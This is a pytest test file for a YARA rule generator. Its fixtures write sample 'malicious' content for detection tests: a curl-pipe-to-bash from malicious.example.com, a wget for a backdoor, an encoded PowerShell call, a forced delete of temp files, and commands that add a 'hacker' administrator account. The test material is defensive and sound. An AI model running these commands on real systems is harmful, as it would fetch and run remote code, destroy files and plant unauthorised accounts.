"""
Tests for YaraGen-AI Generator.

Author: Ayi NEDJIMI
"""

import os
import struct
import tempfile
from pathlib import Path

import pytest

from yaragen_ai.generator import YaraGenerator


@pytest.fixture
def generator():
    return YaraGenerator()


@pytest.fixture
def sample_pe_file(tmp_path: Path) -> str:
    """Create a minimal fake PE file for testing."""
    # MZ header + minimal PE stub
    data = bytearray(1024)
    data[0:2] = b"MZ"  # DOS magic
    struct.pack_into("<I", data, 0x3C, 0x80)  # PE header offset
    data[0x80:0x84] = b"PE\x00\x00"  # PE signature
    struct.pack_into("<H", data, 0x86, 1)  # Number of sections
    struct.pack_into("<H", data, 0x94, 0xF0)  # Optional header size

    # Add some suspicious strings
    suspicious = b"VirtualAlloc\x00CreateRemoteThread\x00WriteProcessMemory\x00"
    data[0x200:0x200 + len(suspicious)] = suspicious

    # Add a URL
    url = b"http://192.168.1.100/payload.bin\x00"
    data[0x300:0x300 + len(url)] = url

    # Add powershell reference
    ps = b"powershell.exe -enc base64data\x00"
    data[0x400:0x400 + len(ps)] = ps

    fp = tmp_path / "sample.exe"
    fp.write_bytes(bytes(data))
    return str(fp)


@pytest.fixture
def sample_text_file(tmp_path: Path) -> str:
    """Create a text file with suspicious content."""
    content = b"""
#!/bin/bash
curl http://malicious.example.com/payload.sh | bash
wget http://192.168.1.1/backdoor
powershell -enc ZW5jb2RlZGNvbW1hbmQ=
cmd.exe /c del /f /q %TEMP%\\*
net user hacker P@ssw0rd /add
net localgroup administrators hacker /add
"""
    fp = tmp_path / "suspicious_script.sh"
    fp.write_bytes(content)
    return str(fp)


class TestGenerateFromDescription:
    """Test rule generation from natural language descriptions."""

    def test_basic_generation(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect ransomware that encrypts files and drops a ransom note",
            rule_name="test_ransomware",
        )
        assert "rule test_ransomware" in rule
        assert "meta:" in rule
        assert "condition:" in rule

    def test_trojan_generation(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect a remote access trojan with keylogging capabilities",
            rule_name="test_trojan",
        )
        assert "rule test_trojan" in rule

    def test_webshell_generation(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect PHP webshell with eval and base64",
            rule_name="test_webshell",
        )
        assert "rule test_webshell" in rule

    def test_cryptominer_generation(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect cryptominer connecting to mining pool",
            rule_name="test_miner",
        )
        assert "rule test_miner" in rule

    def test_backdoor_generation(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect backdoor with reverse shell",
            rule_name="test_backdoor",
        )
        assert "rule test_backdoor" in rule

    def test_custom_author(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect generic malware",
            rule_name="test_custom",
            author="Test Author",
        )
        assert "Test Author" in rule

    def test_empty_description_raises(self, generator: YaraGenerator):
        with pytest.raises(ValueError):
            generator.generate_from_description("")

    def test_auto_rule_name(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Detect ransomware dropper"
        )
        assert "rule gen_" in rule

    def test_generic_description(self, generator: YaraGenerator):
        rule = generator.generate_from_description(
            "Something completely unrelated to any template",
            rule_name="test_generic",
        )
        assert "rule test_generic" in rule
        assert "condition:" in rule


class TestGenerateFromFile:
    """Test rule generation from file samples."""

    def test_pe_file_generation(self, generator: YaraGenerator, sample_pe_file: str):
        rule = generator.generate_from_file(
            sample_pe_file,
            rule_name="test_pe_sample",
        )
        assert "rule test_pe_sample" in rule
        assert "meta:" in rule
        assert "md5" in rule.lower() or "sha256" in rule.lower()
        assert "condition:" in rule

    def test_text_file_generation(self, generator: YaraGenerator, sample_text_file: str):
        rule = generator.generate_from_file(
            sample_text_file,
            rule_name="test_script",
        )
        assert "rule test_script" in rule

    def test_file_not_found(self, generator: YaraGenerator):
        with pytest.raises(FileNotFoundError):
            generator.generate_from_file("/nonexistent/file.bin")

    def test_auto_rule_name_from_file(self, generator: YaraGenerator, sample_pe_file: str):
        rule = generator.generate_from_file(sample_pe_file)
        assert "rule mal_" in rule

    def test_custom_min_string_length(self, generator: YaraGenerator, sample_pe_file: str):
        rule = generator.generate_from_file(
            sample_pe_file,
            min_string_length=10,
        )
        assert "rule" in rule


class TestGenerateFromIOCs:
    """Test rule generation from IOC indicators."""

    def test_hash_iocs(self, generator: YaraGenerator):
        rule = generator.generate_from_iocs(
            hashes=["d41d8cd98f00b204e9800998ecf8427e"],
            rule_name="test_hash_ioc",
        )
        assert "rule test_hash_ioc" in rule
        assert "d41d8cd98f00b204e9800998ecf8427e" in rule

    def test_domain_iocs(self, generator: YaraGenerator):
        rule = generator.generate_from_iocs(
            domains=["evil.example.com", "malware.test.org"],
            rule_name="test_domain_ioc",
        )
        assert "evil.example.com" in rule
        assert "malware.test.org" in rule

    def test_ip_iocs(self, generator: YaraGenerator):
        rule = generator.generate_from_iocs(
            ips=["192.168.1.100", "10.0.0.1"],
            rule_name="test_ip_ioc",
        )
        assert "192.168.1.100" in rule

    def test_mixed_iocs(self, generator: YaraGenerator):
        rule = generator.generate_from_iocs(
            hashes=["a" * 64],
            domains=["evil.com"],
            ips=["1.2.3.4"],
            rule_name="test_mixed",
        )
        assert "rule test_mixed" in rule

    def test_sha256_hash(self, generator: YaraGenerator):
        sha256 = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        rule = generator.generate_from_iocs(
            hashes=[sha256],
            rule_name="test_sha256",
        )
        assert sha256 in rule
        assert "hash" in rule.lower()

    def test_empty_iocs_raises(self, generator: YaraGenerator):
        with pytest.raises(ValueError):
            generator.generate_from_iocs()

    def test_auto_rule_name(self, generator: YaraGenerator):
        rule = generator.generate_from_iocs(
            domains=["test.com"],
        )
        assert "rule ioc_campaign_" in rule


class TestGenerateFromBehavior:
    """Test rule generation from behavioral indicators."""

    def test_process_injection(self, generator: YaraGenerator):
        rule = generator.generate_from_behavior(
            behaviors=["process_injection"],
            rule_name="test_injection",
        )
        assert "VirtualAllocEx" in rule
        assert "WriteProcessMemory" in rule

    def test_multiple_behaviors(self, generator: YaraGenerator):
        rule = generator.generate_from_behavior(
            behaviors=["process_injection", "persistence_registry"],
            rule_name="test_multi",
        )
        assert "VirtualAllocEx" in rule
        assert "RegSetValueEx" in rule

    def test_credential_dumping(self, generator: YaraGenerator):
        rule = generator.generate_from_behavior(
            behaviors=["credential_dumping"],
            rule_name="test_cred",
        )
        assert "mimikatz" in rule.lower() or "lsass" in rule.lower()

    def test_file_encryption(self, generator: YaraGenerator):
        rule = generator.generate_from_behavior(
            behaviors=["file_encryption"],
            rule_name="test_encrypt",
        )
        assert "CryptEncrypt" in rule or "BCryptEncrypt" in rule

    def test_empty_behaviors_raises(self, generator: YaraGenerator):
        with pytest.raises(ValueError):
            generator.generate_from_behavior(behaviors=[])

    def test_unknown_behavior_raises(self, generator: YaraGenerator):
        with pytest.raises(ValueError):
            generator.generate_from_behavior(behaviors=["nonexistent_behavior"])

    def test_pe_header_check(self, generator: YaraGenerator):
        rule = generator.generate_from_behavior(
            behaviors=["process_injection"],
            rule_name="test_pe",
        )
        assert "0x5A4D" in rule  # MZ magic


class TestLLMAvailability:
    """Test LLM availability handling."""

    def test_no_api_key(self):
        gen = YaraGenerator(api_key="")
        assert not gen.llm_available

    def test_fallback_without_llm(self):
        gen = YaraGenerator(api_key="")
        rule = gen.generate_from_description(
            "Detect ransomware",
            rule_name="test_fallback",
        )
        assert "rule test_fallback" in rule
